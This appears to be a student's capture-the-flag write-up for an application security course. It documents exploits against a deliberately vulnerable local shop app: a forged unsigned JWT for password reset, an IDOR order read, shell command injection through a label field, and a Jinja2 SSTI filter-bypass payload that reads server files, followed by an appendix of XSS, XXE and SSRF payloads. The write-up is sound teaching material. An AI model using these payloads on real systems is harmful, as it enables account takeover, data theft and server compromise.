# ScalerKart CTF — Part B Technical Writeups

**Student ID:** 23bcs10061  
**Course:** Application Security | End Term  
**Institution:** Scaler School of Technology  
**Submission:** Part B — 4 challenges × 4 marks = 16 marks

---

## Challenges Selected

| # | Challenge | Vulnerability Class | Points |
|---|-----------|---------------------|--------|
| 1 | Unsigned Reset (Q3) | JWT Algorithm Confusion | 5 |
| 2 | Order Mix-up (Q4) | Broken Object Level Authorization (BOLA / IDOR) | 5 |
| 3 | Label Printer (Q6) | OS Command Injection | 6 |
| 4 | Promo Preview (Q10) | Server-Side Template Injection (SSTI) | 10 |

> **Note on screenshots:** Each writeup below marks where to insert a screenshot. Capture your terminal or browser after running the listed commands/steps against `http://localhost:3000`.

---

## Writeup 1 — Unsigned Reset (Challenge #3)

### 1. Vulnerability Title

**JWT Algorithm Confusion — Accepting `alg: none` Tokens on Password Reset**

### 2. Description

ScalerKart’s password-reset flow issues a signed JWT when a user requests a reset from the forgot-password page. The reset endpoint decodes the token and updates the target user’s password.

The vulnerability exists because the server explicitly accepts tokens whose header declares `alg: none` (unsigned). When `alg` is `none`, the application base64-decodes the payload **without verifying a signature**, while still trusting fields such as `user_id` and `purpose`. An attacker can forge a valid-looking reset token for any user ID and reset that account’s password without knowing the original token or JWT secret.

**Root cause:** Improper JWT validation — algorithm is not pinned, and unsigned tokens are accepted.

### 3. Steps to Reproduce

**Prerequisites:** ScalerKart running locally (`docker compose up`), no login required for reset flow.

**Step 1 — Request a legitimate reset link (to learn token structure)**

Open: `http://localhost:3000/account/forgot-password`

Or via terminal:

```bash
curl -s -X POST http://localhost:3000/account/forgot-password \
  -H "Content-Type: application/json" \
  -d '{"email":"customer2@scalerkart.test"}'
```

Expected response contains a `reset_link` with a JWT token.

**[SCREENSHOT 1]** Browser forgot-password page showing the generated reset link, **or** terminal output with `reset_link`.

**Step 2 — Decode the legitimate token payload**

Copy the token from the response. Decode the middle (payload) segment with:

```bash
# Replace TOKEN with the JWT from Step 1
python3 -c "
import base64, json, sys
token = sys.argv[1]
payload = token.split('.')[1]
payload += '=' * (-len(payload) % 4)
print(json.dumps(json.loads(base64.urlsafe_b64decode(payload)), indent=2))
" "PASTE_TOKEN_HERE"
```

Note fields: `user_id`, `purpose`, `exp`.

**[SCREENSHOT 2]** Terminal showing decoded payload with `user_id` and `purpose: reset`.

**Step 3 — Forge an unsigned (`alg: none`) token**

```bash
python3 << 'EOF'
import base64, json

payload = {
    "user_id": 3,          # customer2
    "purpose": "reset",
    "exp": 9999999999
}
header = base64.urlsafe_b64encode(
    json.dumps({"alg": "none", "typ": "JWT"}).encode()
).rstrip(b"=").decode()
body = base64.urlsafe_b64encode(
    json.dumps(payload).encode()
).rstrip(b"=").decode()
forged = f"{header}.{body}."
print(forged)
EOF
```

**[SCREENSHOT 3]** Terminal printing the forged token (three segments ending with a trailing dot).

**Step 4 — Reset victim password using forged token**

```bash
curl -s -X POST http://localhost:3000/account/reset-password \
  -H "Content-Type: application/json" \
  -d '{"token":"PASTE_FORGED_TOKEN","new_password":"Hacked123!"}'
```

Expected: `{"status":"password reset"}` with HTTP 200.

**[SCREENSHOT 4]** Terminal showing successful `password reset` response.

**Step 5 — Verify account takeover**

```bash
curl -s -c /tmp/cookies.txt -b /tmp/cookies.txt \
  -X POST http://localhost:3000/login \
  -d "username=customer2&password=Hacked123!"
curl -s -b /tmp/cookies.txt http://localhost:3000/ | head -5
```

Expected: Login succeeds and homepage loads.

**[SCREENSHOT 5]** Successful login as `customer2` with the attacker-chosen password.

### 4. Impact

In a production e-commerce application, this allows **full account takeover** of any user (customers, sellers, admins) without credentials. An attacker can:

- Access orders, payment details, and saved addresses
- Modify seller inventory and promotional content
- Lock out legitimate users by changing passwords repeatedly

This is a **critical authentication bypass** with direct financial and privacy consequences.

### 5. Remediation

1. **Reject `alg: none` and other non-approved algorithms** — allow only explicitly configured algorithms (e.g., `HS256` or `RS256`).
2. **Pin the algorithm** when decoding — pass `algorithms=["HS256"]` to the JWT library and never use `get_unverified_header()` to choose the algorithm dynamically.
3. **Use library defaults safely** — e.g., PyJWT with strict algorithm allowlisting.
4. **Bind tokens to context** — include and verify `email` or a one-time nonce stored server-side; invalidate after use.
5. **Short expiry** and rate-limit forgot-password requests.

**Example fix (conceptual):**

```python
payload = jwt.decode(token_str, JWT_SECRET, algorithms=["HS256"])
# Never branch on alg:none or decode without signature verification
```

### 6. CVSS Score

**CVSS v3.1 Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N`

| Metric | Value | Rationale |
|--------|-------|-----------|
| Attack Vector (AV) | Network | Exploit via HTTP API |
| Attack Complexity (AC) | Low | Public endpoint, simple forgery |
| Privileges Required (PR) | None | Forgot-password is unauthenticated |
| User Interaction (UI) | None | No victim click required |
| Scope (S) | Changed | Attacker compromises other user accounts |
| Confidentiality (C) | High | Full account data access |
| Integrity (I) | High | Password and profile modification |
| Availability (A) | None | No direct service disruption |

**Base Score: 9.3 — Critical**

Calculator reference: [FIRST CVSS 3.1 Calculator](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N)

---

## Writeup 2 — Order Mix-up (Challenge #4)

### 1. Vulnerability Title

**Broken Object Level Authorization (BOLA / IDOR) on Order Details API**

### 2. Description

ScalerKart exposes order details at `/api/orders/<order_id>` for authenticated customers. The orders **web page** correctly filters orders by the logged-in user, but the **API endpoint** fetches any order by ID from the database without verifying that the order belongs to the current session’s `user_id`.

The application reports the solve when a user accesses an order belonging to another account — confirming the authorization check is missing on the API while present on the UI. This is a classic **Insecure Direct Object Reference (IDOR)** / **Broken Object Level Authorization (BOLA)** flaw.

**Root cause:** Authorization enforced only on the front door (HTML page), not on the backing API.

### 3. Steps to Reproduce

**Prerequisites:** Log in as `customer1` / `Customer123!`

**Step 1 — View your own orders in the browser**

Open: `http://localhost:3000/orders`

Note your order IDs (e.g., Order #1 for customer1).

**[SCREENSHOT 1]** Orders page showing only customer1’s orders.

**Step 2 — Access another user’s order via API**

From seed data, Order #2 belongs to `customer2`. As `customer1`, call:

```bash
# Login and save session cookie
curl -s -c /tmp/c1.txt -b /tmp/c1.txt \
  -X POST http://localhost:3000/login \
  -d "username=customer1&password=Customer123!"

# Access victim order (ID 2)
curl -s -b /tmp/c1.txt http://localhost:3000/api/orders/2 | python3 -m json.tool
```

Expected response (HTTP 200) includes victim data:

```json
{
  "order_id": 2,
  "total": 999.0,
  "card_last4": "1881",
  "shipping_address": "221B Baker Street, Bengaluru",
  "items": [{"name": "Yoga Mat", "price": 999.0, "quantity": 1}]
}
```

**[SCREENSHOT 2]** Terminal or browser showing full JSON for order belonging to another user.

**Step 3 — Compare with unauthorized expectation**

If authorization worked, customer1 should receive HTTP 403 or 404 for order 2.

**[SCREENSHOT 3]** Side-by-side: customer1’s order #1 (allowed) vs customer2’s order #2 (should be denied but is returned).

### 4. Impact

An authenticated attacker can enumerate order IDs and read **any customer’s**:

- Order totals and purchased items
- **Partial payment card data** (`card_last4`)
- **Shipping addresses** (PII)

In a real marketplace this enables targeted fraud, social engineering, and regulatory violations (GDPR, PCI-DSS scope for cardholder data exposure). Competitors or fraudsters could harvest transaction patterns at scale.

### 5. Remediation

1. **Authorize every API request** — compare `order.user_id` to `session["user_id"]` before returning data; return 403/404 on mismatch.
2. **Use consistent authorization middleware** — same policy for HTML routes and JSON APIs.
3. **Avoid predictable sequential IDs** where possible, or use UUIDs — defense in depth only; authorization is still required.
4. **Audit all object-level endpoints** (`/api/orders/*`, `/api/users/*`, etc.) with an access-control checklist.

**Example fix:**

```python
order = db_fetchone("SELECT ... FROM orders WHERE id = ?", (order_id,))
if order is None or order["user_id"] != session["user_id"]:
    abort(403)
```

### 6. CVSS Score

**CVSS v3.1 Vector:** `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`

| Metric | Value | Rationale |
|--------|-------|-----------|
| Attack Vector (AV) | Network | HTTP API |
| Attack Complexity (AC) | Low | Simple ID enumeration |
| Privileges Required (PR) | Low | Any registered customer account |
| User Interaction (UI) | None | Direct API call |
| Scope (S) | Unchanged | Attacker accesses other users’ data, same security domain |
| Confidentiality (C) | High | PII and financial order data exposed |
| Integrity (I) | None | Read-only in this challenge |
| Availability (A) | None | No service impact |

**Base Score: 6.5 — Medium**

Calculator reference: [FIRST CVSS 3.1 Calculator](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N)

---

## Writeup 3 — Label Printer (Challenge #6)

### 1. Vulnerability Title

**OS Command Injection in Shipping Label Generation**

### 2. Description

Customers can generate shipping labels by submitting a `recipient_name` to `/orders/<order_id>/label`. The server passes this value into a shell command:

```python
subprocess.run(
    f"label-printer '{recipient_name}' --order {order_id}",
    shell=True,
    ...
)
```

Because `shell=True` is used and user input is concatenated into the command string, an attacker can **break out of the quoted string** and inject arbitrary shell commands (e.g., `id`, `cat /etc/passwd`). The output is written to a log file retrievable via `/orders/<order_id>/label/status`.

**Root cause:** Unsafe subprocess invocation with shell metacharacter injection via unsanitized input.

### 3. Steps to Reproduce

**Prerequisites:** Log in as `customer1` / `Customer123!`

**Step 1 — Add item to cart and checkout**

```bash
curl -s -c /tmp/c1.txt -b /tmp/c1.txt \
  -X POST http://localhost:3000/login \
  -d "username=customer1&password=Customer123!"

curl -s -b /tmp/c1.txt -X POST http://localhost:3000/cart/update \
  -H "Content-Type: application/json" \
  -d '{"product_id":1,"quantity":1}'

curl -s -b /tmp/c1.txt -X POST http://localhost:3000/cart/checkout
```

Note the returned `order_id` (e.g., `4`).

**[SCREENSHOT 1]** Checkout response showing `order_id`.

**Step 2 — Submit malicious recipient name**

Payload breaks out of quotes and runs `id`:

```bash
ORDER_ID=4
curl -s -b /tmp/c1.txt -X POST \
  "http://localhost:3000/orders/${ORDER_ID}/label" \
  -H "Content-Type: application/json" \
  -d '{"recipient_name":"test'\''; id; echo '\''"}'
```

**[SCREENSHOT 2]** Terminal showing label queue request accepted (HTTP 200).

**Step 3 — Retrieve command output via status endpoint**

```bash
curl -s -b /tmp/c1.txt \
  "http://localhost:3000/orders/${ORDER_ID}/label/status" | python3 -m json.tool
```

Expected log contains `uid=0(root)` (or similar) from the injected `id` command:

```json
{
  "log": "Label printed for test\nuid=0(root) gid=0(root) groups=0(root)\n --order 4\n"
}
```

**[SCREENSHOT 3]** Status response showing `uid=` output proving command execution.

**Optional UI path:** Orders page → Generate Shipping Label → enter payload in recipient field → Check Status.

**[SCREENSHOT 4]** Browser orders page with label status showing injected command output.

### 4. Impact

Command injection on the server allows an attacker to:

- Read sensitive files (credentials, `.env`, database)
- Exfiltrate customer and payment data
- Install malware, pivot to internal network
- Delete data or disrupt operations (ransomware, DoS)

If the app runs as root (as in the Docker image), impact is **full server compromise**.

### 5. Remediation

1. **Never use `shell=True`** with user-controlled input.
2. **Pass arguments as a list** — no string concatenation:

```python
subprocess.run(
    ["label-printer", recipient_name, "--order", str(order_id)],
    capture_output=True,
    text=True,
)
```

3. **Validate input** — allow only alphanumeric names: `re.match(r'^[A-Za-z0-9 ]+$', recipient_name)`.
4. **Run label service with least privilege** — non-root container user.
5. **Separate label generation** into a sandboxed worker with no network access.

### 6. CVSS Score

**CVSS v3.1 Vector:** `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H`

| Metric | Value | Rationale |
|--------|-------|-----------|
| Attack Vector (AV) | Network | HTTP POST to label endpoint |
| Attack Complexity (AC) | Low | Standard injection payload |
| Privileges Required (PR) | Low | Authenticated customer with an order |
| User Interaction (UI) | None | Direct API exploitation |
| Scope (S) | Changed | Compromises server beyond app context |
| Confidentiality (C) | High | Arbitrary file read possible |
| Integrity (I) | High | Arbitrary command execution |
| Availability (A) | High | Can destroy data or crash services |

**Base Score: 9.9 — Critical**

Calculator reference: [FIRST CVSS 3.1 Calculator](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H)

---

## Writeup 4 — Promo Preview (Challenge #10)

### 1. Vulnerability Title

**Server-Side Template Injection (SSTI) in Banner Preview with Filter Bypass**

### 2. Description

Sellers can preview promotional banner text via `/account/banner-preview?message=...`. The server renders the message with Jinja2’s `render_template_string()`:

```python
rendered = render_template_string(f"<p>{message}</p>")
```

User input is embedded directly in a template string, so Jinja2 expressions (`{{ ... }}`) are evaluated server-side. A blacklist blocks substrings like `os`, `import`, `__globals__`, etc., but attackers can **bypass filters** using Jinja2 string concatenation (`~`) and indirect access via `lipsum.__globals__` to reach `open()` and read arbitrary files (e.g., `/app/data/canary_ssti.txt`).

**Root cause:** User input treated as template code; insufficient blacklist-only filtering.

### 3. Steps to Reproduce

**Prerequisites:** Log in as `seller1` / `Seller123!`

**Step 1 — Confirm normal preview**

Open in browser (while logged in as seller1):

```
http://localhost:3000/account/banner-preview?message=Hello%20ScalerKart
```

Expected: HTML showing `<p>Hello ScalerKart</p>`.

**[SCREENSHOT 1]** Browser showing normal banner preview.

**Step 2 — Confirm blacklist blocks naive payloads**

Try blocked payload:

```
http://localhost:3000/account/banner-preview?message={{config}}
```

Expected: HTTP 400 `Blocked`.

**[SCREENSHOT 2]** Browser or curl showing `Blocked` response for `config` payload.

**Step 3 — Bypass filter and read server file**

Filter-bypass payload (concatenates `__globals__` to evade blacklist):

```bash
curl -s -c /tmp/s1.txt -b /tmp/s1.txt \
  -X POST http://localhost:3000/login \
  -d "username=seller1&password=Seller123!"

curl -s -b /tmp/s1.txt \
  "http://localhost:3000/account/banner-preview?message=%7B%7Blipsum%5B%28%27__gl%27~%27obals__%27%29%5D%5B%27__builtins__%27%5D%5B%27open%27%5D%28%27/app/data/canary_ssti.txt%27%29.read%28%29%7D%7D"
```

Decoded payload:

```
{{lipsum[('__gl'~'obals__')]['__builtins__']['open']('/app/data/canary_ssti.txt').read()}}
```

Expected: Response body contains the canary secret from the server filesystem.

**[SCREENSHOT 3]** Terminal or browser showing leaked file contents in preview HTML.

**Step 4 — Seller dashboard path (optional)**

Navigate: Seller Dashboard → Banner Preview field → paste payload → Preview.

**[SCREENSHOT 4]** Seller dashboard banner preview UI with leaked secret visible.

### 4. Impact

SSTI often equals **remote code execution**. Even with partial exploitation, attackers can:

- Read environment variables, database credentials, JWT secrets
- Read `/etc/passwd`, application source, customer data files
- In many Jinja2 setups, escalate to full RCE via `__import__('os').popen(...)`

For ScalerKart, file read proves access to secrets that enable further attacks (JWT forgery, database access).

### 5. Remediation

1. **Never use `render_template_string()` on user input** — pass user text as a **variable** to a static template:

```python
render_template("banner_preview.html", message=message)
# In template: <p>{{ message }}</p>  (auto-escaped)
```

2. **Use Jinja2 auto-escaping** for HTML contexts.
3. **Do not rely on blacklists** — they are routinely bypassed.
4. **Sandbox template environments** if dynamic templates are unavoidable (Jinja2 SandboxedEnvironment with strict limits).
5. **Separate preview service** with no filesystem access.

### 6. CVSS Score

**CVSS v3.1 Vector:** `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H`

| Metric | Value | Rationale |
|--------|-------|-----------|
| Attack Vector (AV) | Network | HTTP GET parameter |
| Attack Complexity (AC) | Low | Known SSTI bypass patterns |
| Privileges Required (PR) | Low | Seller account required |
| User Interaction (UI) | None | Direct request |
| Scope (S) | Changed | Server filesystem / secrets accessed |
| Confidentiality (C) | High | Arbitrary file read |
| Integrity (I) | High | SSTI can lead to code execution |
| Availability (A) | High | RCE enables DoS |

**Base Score: 9.9 — Critical**

Calculator reference: [FIRST CVSS 3.1 Calculator](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H)

---

## Appendix A — Technical Quiz Answers (4 pts)

| Question | Answer | Explanation |
|----------|--------|-------------|
| Q1. SQL string concatenation in search | **C) SQL Injection** | User input joined into SQL enables injection. |
| Q2. JWT three Base64 parts | **B) Header, Payload, Signature** | Standard JWT structure. |
| Q3. `/api/orders/<id>` without ownership check | **C) Broken Object Level Authorization (BOLA / IDOR)** | Object access without authorization. |
| Q4. Header preventing script loading external resources | **D) Content-Security-Policy** | CSP restricts resource origins (e.g., `script-src`). |

---

## Appendix B — Quick Reference (All Challenges 2–12)

| # | Challenge | Vulnerability | Key Exploit |
|---|-----------|---------------|-------------|
| 2 | Brand Spotlight | Reflected XSS | `/products?brand="><img src=x onerror=fetch('/proof/reflect_brand')><input value="` + report-bug URL |
| 3 | Unsigned Reset | JWT `alg:none` | Forge unsigned token → reset password |
| 4 | Order Mix-up | BOLA/IDOR | `GET /api/orders/2` as customer1 |
| 5 | Supplier Upload | XXE in SVG | SVG with `<!ENTITY xxe SYSTEM "file:///app/data/canary_xxe.txt">` |
| 6 | Label Printer | Command injection | `recipient_name`: `test'; id; echo '` |
| 7 | Review Board | Stored XSS | `<img src=x onerror=fetch('/proof/stored_review')>` + seller reviews page |
| 8 | Wishlist Window | DOM XSS via postMessage | Open `/wishlist`, postMessage HTML to `#notice` |
| 9 | Address Eraser | CSRF (GET) | Victim visits `/account/address/remove/<id>` |
| 10 | Promo Preview | SSTI | `{{lipsum[('__gl'~'obals__')]...open('/app/data/canary_ssti.txt').read()}}` |
| 11 | Zero Checkout | Business logic | Cart: +1 item, -100 quantity on another → total ≤ 0 |
| 12 | Image Fetch | SSRF | `image_url`: `http://127.0.0.1:5000/internal/seller-api-key` |

---

## Appendix C — Test Credentials

| Role | Username | Password |
|------|----------|----------|
| Customer | customer1 | Customer123! |
| Seller | seller1 | Seller123! |

**Flag Server:** https://scalerkart-flag-server.onrender.com  
**Local App:** http://localhost:3000

---

*Document prepared for Part B submission via Google Form. Insert screenshots at marked locations before submitting.*
